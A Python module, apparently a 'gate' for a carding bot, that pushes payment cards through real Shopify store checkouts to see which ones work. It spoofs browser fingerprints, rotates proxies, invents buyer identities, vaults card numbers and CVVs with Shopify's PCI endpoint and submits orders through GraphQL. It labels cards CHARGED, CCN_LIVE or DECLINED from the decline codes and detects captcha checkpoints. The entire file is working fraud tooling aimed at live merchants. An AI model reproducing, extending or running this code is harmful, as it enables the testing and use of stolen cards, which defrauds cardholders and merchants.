# -*- coding: utf-8 -*-
# ╔══════════════════════════════════════════════════════╗
# ║  GATE SHOPIFY v1.0 — Shopify Checkout Module         ║
# ║  + UA profiles from gate.py                          ║
# ║  + proxy pool management                             ║
# ║  + GraphQL checkout (from v3.0)                      ║
# ╚══════════════════════════════════════════════════════╝
import os, json, random, re, time, uuid, threading, collections
import html as _html
from urllib.parse import urlparse, parse_qs

try:
    from curl_cffi import requests as _curl_requests
    _CURL_OK = True
except ImportError:
    _curl_requests = None
    _CURL_OK = False
    import requests as _requests

try:
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options as ChromeOptions
    _SELENIUM_OK = True
except ImportError:
    _SELENIUM_OK = False

import requests as _plain

SCRIPT_DIR        = os.path.dirname(os.path.abspath(__file__))
USER_PROXIES_FILE = os.path.join(SCRIPT_DIR, "user_proxies.json")
SHOPIFY_FILE      = os.path.join(SCRIPT_DIR, "shopify.json")
STORES_FILE       = os.path.join(SCRIPT_DIR, "shopify_stores.json")

_ensure_created = False
def _ensure_files():
    global _ensure_created
    if _ensure_created: return
    _ensure_created = True
    for p, d in ((USER_PROXIES_FILE, {}), (SHOPIFY_FILE, {}), (STORES_FILE, [])):
        if not os.path.exists(p):
            try:
                json.dump(d, open(p, "w", encoding="utf-8"), indent=2)
            except Exception: pass
_ensure_files()

# ─── UA / Device profiles (from gate.py) ───
_ANDROID_MODELS = [
    ("Pixel 7", "14", 915, 412), ("Pixel 8", "14", 919, 412),
    ("SM-S918B", "14", 891, 411), ("SM-S928B", "14", 900, 412),
    ("22111317PI", "13", 892, 412), ("CPH2581", "14", 945, 412),
]
_CHROME_VERSIONS = ["125", "126", "127", "128"]
_GREASE_BRANDS = ['"Not;A=Brand";v="99"', '"Not.A/Brand";v="24"', '"Not_A Brand";v="24"']
_LOCALES = [("en-IN", -330), ("en-US", -330), ("en-GB", 0)]
_IOS_DEVICES = [
    ("17_4", "17.4", 852, 393), ("17_3", "17.3", 852, 393),
    ("16_6", "16.6", 844, 390),
]

def _generate_android_profile():
    model, ver, h, w = random.choice(_ANDROID_MODELS)
    major = random.choice(_CHROME_VERSIONS)
    grease = random.choice(_GREASE_BRANDS)
    lang, tz = random.choice(_LOCALES)
    brand_parts = [grease, f'"Google Chrome";v="{major}"', f'"Chromium";v="{major}"']
    random.shuffle(brand_parts)
    return {
        "name": f"{model} · Android {ver} · Chrome {major}",
        "ua": f"Mozilla/5.0 (Linux; Android {ver}; {model}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{major}.0.0.0 Mobile Safari/537.36",
        "sec_ch_ua": ", ".join(brand_parts),
        "sec_ch_ua_mobile": "?1", "sec_ch_ua_platform": '"Android"',
        "sec_ch_ua_model": f'"{model}"', "sec_ch_ua_platform_version": f'"{ver}.0.0"',
        "screen_h": h, "screen_w": w, "color_depth": 24, "tz": tz, "lang": lang,
    }

def _generate_ios_profile():
    os_ver, safari_ver, h, w = random.choice(_IOS_DEVICES)
    lang, tz = random.choice(_LOCALES)
    return {
        "name": f"iPhone · iOS {os_ver.replace('_', '.')} · Safari {safari_ver}",
        "ua": f"Mozilla/5.0 (iPhone; CPU iPhone OS {os_ver} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{safari_ver} Mobile/15E148 Safari/604.1",
        "sec_ch_ua": "", "sec_ch_ua_mobile": "", "sec_ch_ua_platform": "",
        "sec_ch_ua_model": "", "sec_ch_ua_platform_version": "",
        "screen_h": h, "screen_w": w, "color_depth": 24, "tz": tz, "lang": lang,
    }

def _pick_device_profile():
    return _generate_android_profile() if random.random() < 0.75 else _generate_ios_profile()

# ─── Proxy helpers (from gate.py) ───
_state_lock = threading.Lock()

def _read_json(path, default):
    if not os.path.exists(path): return default
    try: return json.load(open(path, encoding="utf-8"))
    except Exception: return default

def _write_json(path, data):
    try: json.dump(data, open(path, "w", encoding="utf-8"), indent=2)
    except Exception: pass

def get_user_proxies(user_id):
    data = _read_json(USER_PROXIES_FILE, {})
    return data.get(str(user_id), []) if isinstance(data, dict) else []

def add_user_proxy(user_id, raw):
    raw = (raw or "").strip()
    if not raw: return False
    with _state_lock:
        data = _read_json(USER_PROXIES_FILE, {})
        if not isinstance(data, dict): data = {}
        uid = str(user_id)
        pool = data.setdefault(uid, [])
        if raw in pool: return False
        pool.append(raw); _write_json(USER_PROXIES_FILE, data)
    return True

def remove_user_proxy(user_id, raw):
    raw = (raw or "").strip()
    if not raw: return False
    with _state_lock:
        data = _read_json(USER_PROXIES_FILE, {})
        if not isinstance(data, dict): return False
        uid = str(user_id); pool = data.get(uid, [])
        if raw in pool:
            pool.remove(raw); _write_json(USER_PROXIES_FILE, data); return True
    return False

def clear_user_proxies(user_id):
    with _state_lock:
        data = _read_json(USER_PROXIES_FILE, {})
        if not isinstance(data, dict): data = {}
        data.pop(str(user_id), None); _write_json(USER_PROXIES_FILE, data)

def _parse_proxy(raw):
    parts = raw.strip().split(":")
    if len(parts) == 4:
        h, p, u, pw = parts
        return f"http://{u}:{pw}@{h}:{p}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

def _headers_for(device):
    h = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "accept-language": f"{device['lang']},en;q=0.9",
        "user-agent": device["ua"],
        "cache-control": "max-age=0",
    }
    if device["sec_ch_ua"]:
        h["sec-ch-ua"] = device["sec_ch_ua"]
        h["sec-ch-ua-mobile"] = device["sec_ch_ua_mobile"]
        h["sec-ch-ua-platform"] = device["sec_ch_ua_platform"]
        h["sec-ch-ua-model"] = device["sec_ch_ua_model"]
        h["sec-ch-ua-platform-version"] = device["sec_ch_ua_platform_version"]
    return h

def _build_session(proxy_pool=None, device=None):
    device = device or _pick_device_profile()
    s = _plain.Session()
    s.device = device
    s.proxy_used = None
    s.headers.update(_headers_for(device))
    if proxy_pool:
        raw = random.choice(proxy_pool) if isinstance(proxy_pool, (list, tuple)) else str(proxy_pool)
        s.proxy_used = raw
        purl = _parse_proxy(raw)
        if purl:
            s.proxies.update({"http": purl, "https": purl})
    return s

def get_ip(session):
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip"):
        try:
            r = session.get(url, timeout=6)
            if r.status_code == 200 and r.text.strip(): return r.text.strip()
        except Exception: continue
    return ""

# ─── Shopify internals (from v3.0) ───
_UA_POOL = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
]

CCN_LIVE_CODES = {"INSUFFICIENT_FUNDS", "INVALID_CVC", "EXPIRED_CARD"}
APPROVAL_CODES = {"INSUFFICIENT_FUNDS", "INVALID_CVC", "EXPIRED_CARD"}
SITE_SKIP_CODES = {"BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP", "PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE"}

_SUBMIT_QUERY = (
    "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],"
    "$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){"
    "submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields "
    "postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){"
    "...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitFailed{reason __typename}"
    "...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}"
    "...on Throttled{pollAfter pollUrl queueToken __typename}"
    "...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}"
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token __typename}"
    "...on ProcessingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id __typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"
)
_POLL_QUERY = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!){"
    "receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}"
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}"
    "...on ProcessingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"
)

def _find_between(s, a, b):
    try:
        i = s.find(a)
        if i == -1: return ""
        i += len(a); j = s.find(b, i)
        return s[i:j] if j != -1 else ""
    except Exception: return ""

class _Http:
    def __init__(self, proxy=None):
        self._curl = self._req = None
        self.proxy = proxy
        if _CURL_OK:
            try:
                kw = {"impersonate": "chrome136"}
                if proxy: kw["proxies"] = {"http": proxy, "https": proxy}
                self._curl = _curl_requests.Session(**kw); self._curl.verify = False
            except Exception: self._curl = None
        if self._curl is None:
            self._req = _plain.Session(); self._req.verify = False
            if proxy: self._req.proxies = {"http": proxy, "https": proxy}
        self._http = self._curl or self._req
    @property
    def cookies(self): return getattr(self._http, "cookies", {})
    def get(self, url, **kw): kw.setdefault("timeout", 30); return self._http.get(url, **kw)
    def post(self, url, **kw): kw.setdefault("timeout", 30); return self._http.post(url, **kw)

class _ShopifyChecker:
    def __init__(self, base_url, proxy=None):
        self.base_url = base_url.rstrip("/")
        self.http = _Http(proxy); self.session = self.http
        self.headers = {
            "accept": "*/*", "accept-language": "en-US,en;q=0.9",
            "sec-ch-ua": '"Chromium";v="136", "Google Chrome";v="136"',
            "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin", "user-agent": random.choice(_UA_POOL),
        }
        self.checkout_id = self.variant_id = self.product_id = None
        self.product_title = self.product_price = self.checkout_url = None
        self._checkout_html_from_start = self.session_token = self.signature = self.stable_id = None
        self.queue_token = self.client_id = self.visit_token = self.shop_id = self.cart_token = None
        self.payment_method_identifier = self.checkpoint_data = self.delivery_line_stable_id = None
        self.requires_shipping = True
        self.graphql_base = self.build_id = self.pci_build_hash = None
        self._last_responses = []

    def _log(self, m): print(f"[Shopify] {m}", flush=True)

    def _addr(self):
        fn = random.choice(["James","Mary","Robert","John","Jennifer","Michael","Linda","David","Susan"])
        ln = random.choice(["Smith","Jones","Taylor","Brown","Williams","Wilson","Johnson","Davies"])
        st = f"{random.randint(100,9999)} {random.choice(['Maple St','Oak Ave','Broadway'])}"
        c, s, z = random.choice([("Ketchikan","AK","99901"),("Los Angeles","CA","90001"),("New York","NY","10001")])
        return {"firstName":fn,"lastName":ln,"address1":st,"city":c,"zoneCode":s,"postalCode":z,
                "countryCode":"US","phone":f"+1703{random.randint(210,999)}{random.randint(1000,9999)}",
                "company":"".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5))}

    def init_session(self):
        self._log("STEP 1 — /cart.js")
        try:
            r = self.session.get(f"{self.base_url}/cart.js", headers=self.headers)
            self._log(f"cart.js status={r.status_code}")
            if r.status_code not in (200, 302): return False
        except Exception as e:
            self._log(f"cart.js err: {e}"); return False
        ck = self.session.cookies
        self.client_id = ck.get("_shopify_y") or str(uuid.uuid4())
        self.visit_token = ck.get("_shopify_s") or str(uuid.uuid4())
        try: cd = r.json() if r.status_code == 200 else {}
        except Exception: cd = {}
        self.cart_token = cd.get("token","") or ""
        return True

    def cheapest(self):
        self._log("STEP 3 — cheapest")
        try:
            r = self.session.get(f"{self.base_url}/products.json", headers=self.headers)
            prods = r.json().get("products", [])
            best = None; best_p = None; mp = float("inf")
            for p in prods:
                for v in p["variants"]:
                    if v.get("available"):
                        pr = float(v["price"])
                        if pr < mp: mp = pr; best = v; best_p = p; self.product_id = p["id"]
            if best:
                self.variant_id = best["id"]; self.product_price = best.get("price")
                self.product_title = best_p.get("title","") if best_p else ""
                return True
            return False
        except Exception as e:
            self._log(f"cheapest err: {e}"); return False

    def add_cart(self):
        self._log("STEP 4 — cart/add.js")
        url = f"{self.base_url}/cart/add.js"
        h = self.headers.copy()
        h.update({"content-type":"application/x-www-form-urlencoded; charset=UTF-8",
                  "accept":"application/json, text/javascript, */*; q=0.01",
                  "x-requested-with":"XMLHttpRequest",
                  "origin":self.base_url, "referer":f"{self.base_url}/cart"})
        data = {"id": self.variant_id, "quantity": 1, "form_type": "product", "utf8": "✓"}
        try: r = self.session.post(url, data=data, headers=h)
        except Exception as e:
            self._log(f"cart err: {e}"); return False
        self._log(f"cart/add status={r.status_code} body={r.text[:200]}")
        if r.status_code == 200:
            try: self.cart_token = r.json().get("cart_token", self.cart_token) or self.cart_token
            except Exception: pass
            return True
        return False

    def start_checkout(self):
        self._log("STEP 9 — start checkout")
        url = f"{self.base_url}/cart"
        h = self.headers.copy()
        h.update({"accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                  "content-type":"application/x-www-form-urlencoded","cache-control":"max-age=0",
                  "origin":self.base_url,"referer":f"{self.base_url}/cart",
                  "sec-fetch-dest":"document","sec-fetch-mode":"navigate","sec-fetch-user":"?1",
                  "upgrade-insecure-requests":"1"})
        data = f'updates%5B%5D=1&checkout=&cart_token={self.cart_token or ""}'
        r = self.session.post(url, data=data, headers=h)
        self.checkout_url = r.url; self._checkout_html_from_start = r.text
        m = re.search(r"/checkouts/(?:cn/)?([a-zA-Z0-9]+)", self.checkout_url)
        if m: self.checkout_id = m.group(1); return True
        return False

    def extract_tokens(self):
        self._log("STEP 10 — extract tokens")
        html = self._checkout_html_from_start or ""
        from_start = bool(html and "paymentMethodIdentifier" in html)
        tries = 3
        while not from_start and tries > 0:
            tries -= 1; time.sleep(2.0)
            if self.start_checkout():
                html = self._checkout_html_from_start or ""
                from_start = bool(html and "paymentMethodIdentifier" in html)
        m = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', html)
        if m: self.session_token = m.group(1)
        if not self.session_token:
            for p in [r'"sessionToken"\s*:\s*"(AAEB[^"]+)"', r'(AAEB[A-Za-z0-9_\-]{30,})']:
                m = re.search(p, html)
                if m: self.session_token = m.group(1); break
        for p in [r'"shopifyPaymentRequestIdentificationSignature"\s*:\s*"(eyJ[^"]+)"',
                  r'"signature"\s*:\s*"(eyJ[^"]+)"',
                  r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)']:
            m = re.search(p, html)
            if m: self.signature = m.group(1); break
        m = re.search(r'"stableId"\s*:\s*"([0-9a-f-]{36})"', html)
        self.stable_id = m.group(1) if m else str(uuid.uuid4())
        self.queue_token = _find_between(html, 'queueToken&quot;:&quot;', '&quot;') or None
        self.payment_method_identifier = _find_between(html, 'paymentMethodIdentifier&quot;:&quot;', '&quot;') or None
        cp = _find_between(html, 'checkpointToken&quot;:&quot;', '&quot;') or _find_between(html, 'captchaToken&quot;:&quot;', '&quot;')
        self.checkpoint_data = {"token": cp} if cp else None
        self.delivery_line_stable_id = _find_between(html, 'deliveryLineStableId&quot;:&quot;', '&quot;') or None
        m = re.search(r'deliveryMethodTypes&quot;:\[&quot;([^&]+)&quot;', html)
        self.requires_shipping = (m.group(1) != "NONE") if m else ('requiresShipping&quot;:false' not in html)
        m = re.search(r'"buildId"\s*:\s*"([a-f0-9]{40})"', html)
        self.build_id = m.group(1) if m else "4663384ede457d59be87980de7797171b19f2a1b"
        pm = re.search(r"checkout\.pci\.shopifyinc\.com/build/([a-f0-9]+)/", html)
        self.pci_build_hash = pm.group(1) if pm else "a8e4a94"
        parsed = urlparse(self.checkout_url)
        self.graphql_base = f"{parsed.scheme}://{parsed.netloc}" if ("shopify.com" in parsed.netloc and "checkout." in parsed.netloc) else self.base_url
        return bool(self.session_token)

    def vault(self, cc):
        parts = cc.strip().split("|")
        if len(parts) != 4: return None
        num, mo, yr, cvv = parts
        a = self._addr()
        url = "https://checkout.pci.shopifyinc.com/sessions"
        h = {"accept":"application/json","content-type":"application/json",
             "origin":"https://checkout.pci.shopifyinc.com",
             "referer":f"https://checkout.pci.shopifyinc.com/build/{self.pci_build_hash}/number-ltr.html",
             "user-agent":self.headers.get("user-agent","")}
        if self.signature: h["shopify-identification-signature"] = self.signature
        p = {"credit_card":{"number":num.strip(),"month":int(mo.strip()),"year":int(yr.strip()),
            "verification_value":cvv.strip(),"start_month":None,"start_year":None,"issue_number":"",
            "name":f"{a['firstName']} {a['lastName']}"},
            "payment_session_scope":urlparse(self.base_url).netloc}
        try: r = self.session.post(url, json=p, headers=h)
        except Exception: return None
        if r.status_code in (200, 201):
            try: return r.json().get("id")
            except Exception: return None
        return None

    def _delivery(self, a, dest_changed=False):
        sid = self.stable_id
        line = {"selectedDeliveryStrategy":{"deliveryStrategyMatchingConditions":
                {"estimatedTimeInTransit":{"any":True},"shipments":{"any":True}},"options":{}},
                "targetMerchandiseLines":{"lines":[{"stableId":sid}]},
                "deliveryMethodTypes":["SHIPPING"],"expectedTotalPrice":{"any":True},
                "destinationChanged":dest_changed,
                "destination":{"streetAddress":{"address1":a["address1"],"address2":"",
                    "city":a["city"],"countryCode":a["countryCode"],"postalCode":a["postalCode"],
                    "company":a.get("company",""),"firstName":a["firstName"],"lastName":a["lastName"],
                    "zoneCode":a["zoneCode"],"phone":a["phone"]}}}
        if not self.requires_shipping:
            line["deliveryMethodTypes"] = ["NONE"]; line["destinationChanged"] = False
            line.pop("destination", None)
        if self.delivery_line_stable_id: line["stableId"] = self.delivery_line_stable_id
        return {"deliveryLines":[line],"noDeliveryRequired":[],"useProgressiveRates":False,
                "prefetchShippingRatesStrategy":None}

    def gql_headers(self):
        h = self.headers.copy()
        h.update({"accept":"application/json","content-type":"application/json",
            "origin":self.base_url,"referer":self.checkout_url or self.base_url,
            "shopify-checkout-client":"checkout-web/1.0",
            "shopify-checkout-source":f'id="{self.checkout_id}", type="cn"',
            "x-checkout-one-session-token":self.session_token or "",
            "x-checkout-web-deploy-stage":"production",
            "x-checkout-web-source-id":self.checkout_id or "",
            "x-checkout-web-build-id":self.build_id or "4663384ede457d59be87980de7797171b19f2a1b"})
        return h

    def submit_payload(self, sid, a):
        email = f"{a['firstName'].lower()}{random.randint(10,99)}@gmail.com"
        return {"query":_SUBMIT_QUERY,"operationName":"SubmitForCompletion",
            "variables":{"attemptToken":f"{self.checkout_id}-{random.random()}","metafields":[],
            "analytics":{"requestUrl":f"{self.base_url}/checkouts/cn/{self.checkout_id}","pageId":str(uuid.uuid4()).upper()},
            "input":{"checkpointData":self.checkpoint_data,"sessionInput":{"sessionToken":self.session_token},
                "queueToken":self.queue_token,"discounts":{"lines":[],"acceptUnexpectedDiscounts":True},
                "delivery":self._delivery(a, False),
                "merchandise":{"merchandiseLines":[{"stableId":self.stable_id,"quantity":{"items":{"value":1}},
                    "expectedTotalPrice":{"any":True},
                    "merchandise":{"productVariantReference":{
                        "id":f"gid://shopify/ProductVariantMerchandise/{self.variant_id}",
                        "variantId":f"gid://shopify/ProductVariant/{self.variant_id}",
                        "properties":[],"sellingPlanId":None,"sellingPlanDigest":None}},
                    "lineComponentsSource":None,"lineComponents":[]}]},
                "payment":{"totalAmount":{"any":True},"paymentLines":[{
                    "paymentMethod":{"directPaymentMethod":{
                        "paymentMethodIdentifier":self.payment_method_identifier,"sessionId":sid,
                        "billingAddress":{"streetAddress":{"address1":a["address1"],"address2":"",
                            "city":a["city"],"countryCode":a["countryCode"],"postalCode":a["postalCode"],
                            "company":a.get("company",""),"firstName":a["firstName"],"lastName":a["lastName"],
                            "zoneCode":a["zoneCode"],"phone":a["phone"]}}}},
                    "amount":{"any":True},"dueAt":None}],
                    "billingAddress":{"streetAddress":{"address1":a["address1"],"address2":"",
                        "city":a["city"],"countryCode":a["countryCode"],"postalCode":a["postalCode"],
                        "company":a.get("company",""),"firstName":a["firstName"],"lastName":a["lastName"],
                        "zoneCode":a["zoneCode"],"phone":a["phone"]}}},
                "buyerIdentity":{"buyerIdentity":{"presentmentCurrency":"USD","countryCode":"US"},
                    "contactInfoV2":{"emailOrSms":{"value":email,"emailOrSmsChanged":False}},
                    "marketingConsent":[{"email":{"value":email}}],"shopPayOptInPhone":{"countryCode":"US"}},
                "tip":{"tipLines":[]},"taxes":{"proposedAllocations":None,"proposedTotalAmount":{"any":True},
                    "proposedTotalIncludedAmount":None,"proposedMixedStateTotalAmount":None,"proposedExemptions":[]},
                "note":{"message":None,"customAttributes":[]},"localizationExtension":{"fields":[]},
                "nonNegotiableTerms":None,
                "scriptFingerprint":{"signature":None,"signatureUuid":None,"lineItemScriptChanges":[],
                    "paymentScriptChanges":[],"shippingScriptChanges":[]},
                "optionalDuties":{"buyerRefusesDuties":False}}}}

    def poll(self, rid, tries=12, delay=0.6):
        if not rid: return ("ERROR", rid, {"msg":"no receipt"})
        url = f"{self.graphql_base}/checkouts/unstable/graphql"; h = self.gql_headers()
        last = None
        for i in range(tries):
            try: r = self.session.post(url, json={"query":_POLL_QUERY,"operationName":"PollForReceipt",
                    "variables":{"receiptId":rid,"sessionToken":self.session_token}}, headers=h)
            except Exception: time.sleep(delay); continue
            if r.status_code != 200: time.sleep(delay); continue
            try: res = r.json()
            except Exception: time.sleep(delay); continue
            rec = (res.get("data") or {}).get("receipt") or {}
            tn = rec.get("__typename",""); last = tn
            if tn == "ProcessedReceipt" or rec.get("orderIdentity"): return ("CHARGED", rid, rec)
            if tn == "FailedReceipt":
                e = rec.get("processingError") or {}; code = e.get("code","UNKNOWN"); msg = e.get("messageUntranslated","")
                if "CAPTCHA" in code.upper(): return ("CAPTCHA", rid, {"code":code,"msg":msg})
                return ("DECLINED", rid, {"code":code,"msg":msg})
            if tn == "ActionRequiredReceipt": return ("ACTION_REQUIRED", rid, rec)
            time.sleep(delay)
        return ("PENDING", rid, {"msg":f"timeout last={last}"})

    def submit(self, sid, a):
        if not (self.session_token and sid): return None
        if not self.payment_method_identifier: return {"__reject__":"NO_PAYMENT_METHOD_IDENTIFIER"}
        url = f"{self.graphql_base}/checkouts/unstable/graphql"; h = self.gql_headers()
        p = self.submit_payload(sid, a)
        for n in range(12):
            try: r = self.session.post(url, json=p, headers=h)
            except Exception: return None
            try: res = r.json()
            except Exception: return None
            if "errors" in res and res.get("data") is None: return None
            sub = (res.get("data") or {}).get("submitForCompletion", {})
            tn = sub.get("__typename","")
            if tn in ("SubmitSuccess","SubmitAlreadyAccepted","SubmittedForCompletion"):
                return (sub.get("receipt") or {}).get("id")
            if tn == "Throttled":
                self.queue_token = sub.get("queueToken", self.queue_token)
                time.sleep(max(1.0, (sub.get("pollAfter",1000) or 1000)/1000.0))
                p["variables"]["input"]["queueToken"] = self.queue_token; continue
            if tn == "CheckpointDenied": return {"__reject__":"CAPTCHA_REQUIRED"}
            if tn == "SubmitRejected":
                codes = [e.get("code","") for e in sub.get("errors",[])]
                if any(c in codes for c in ("WAITING_PENDING_TERMS","TAX_NEW_TAX_MUST_BE_ACCEPTED","PENDINGTERMVIOLATION")):
                    return {"__reject__":"WAITING_PENDING_TERMS"}
                if "PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE" in codes: return {"__reject__":"PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE"}
                if any(c in SITE_SKIP_CODES for c in codes): return {"__reject__":codes[0]}
                return {"__reject__":codes[0] if codes else "SUBMIT_REJECTED"}
            if tn == "SubmitFailed": return None
            time.sleep(0.5)
        return None

    def run(self, cc):
        if not self.init_session(): return ("ERROR","session_init_failed")
        if not self.cheapest(): return ("ERROR","no_product")
        if not self.add_cart(): return ("ERROR","cart_add_failed")
        if not self.start_checkout(): return ("ERROR","checkout_start_failed")
        if not self.extract_tokens(): return ("ERROR","no_session_token")
        if not self.payment_method_identifier: return ("GATEWAY_UNAVAILABLE","NO_PAYMENT_METHOD_IDENTIFIER")
        sid = self.vault(cc)
        if not sid: return ("ERROR","vault_failed")
        a = self._addr()
        res = self.submit(sid, a)
        if isinstance(res, dict) and "__reject__" in res:
            code = res["__reject__"]
            if code in CCN_LIVE_CODES: return ("CCN_LIVE", code)
            if code in APPROVAL_CODES: return ("APPROVED", code)
            if code == "CAPTCHA_REQUIRED": return ("CAPTCHA", code)
            if code in ("WAITING_PENDING_TERMS","PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE"): return ("GATEWAY_UNAVAILABLE", code)
            return ("DECLINED", code)
        if not res: return ("ERROR","no_receipt")
        st, rid, d = self.poll(res)
        if st == "CHARGED":
            oi = (d or {}).get("orderIdentity") or {}
            return ("CHARGED", f"{rid} order={oi.get('id','')}")
        if st == "DECLINED":
            code = (d or {}).get("code","UNKNOWN"); msg = (d or {}).get("msg","")
            if code in CCN_LIVE_CODES: return ("CCN_LIVE", f"{code} | {msg}")
            return ("DECLINED", f"{code} | {msg}")
        if st == "CAPTCHA": return ("CAPTCHA", (d or {}).get("code",""))
        if st == "PENDING": return ("PENDING", str(d))
        if st == "ACTION_REQUIRED": return ("PENDING","3ds_required")
        return ("ERROR", str(d))

def _get_store_url():
    stores = _read_json(STORES_FILE, [])
    if stores and isinstance(stores, list):
        first = stores[0]
        return first.get("url") if isinstance(first, dict) else first
    return "https://obliphica.com"

def process_card_shopify(card, card_expiry, cvv, proxy_pool=None, **kwargs):
    t0 = time.time()
    store = kwargs.get("store_url") or _get_store_url()
    picked = random.choice(proxy_pool) if proxy_pool else None
    proxy_url = _parse_proxy(picked) if picked else None
    try:
        print(f"[Shopify] start card={card[:4]}...{card[-4:]} store={store}", flush=True)
        c = _ShopifyChecker(store, proxy=proxy_url)
        ip = "N/A"
        try: ip = get_ip(c.session) or "N/A"
        except Exception: pass
        mm, yy = card_expiry.split("/")
        status, msg = c.run(f"{card}|{mm}|{yy}|{cvv}")
        elapsed = time.time() - t0
        print(f"[Shopify] done status={status} msg={msg} ip={ip} elapsed={elapsed:.1f}s", flush=True)
        return status, msg, ip, picked
    except Exception as e:
        print(f"[Shopify] err: {e}", flush=True)
        return "ERROR", str(e)[:120], "N/A", picked
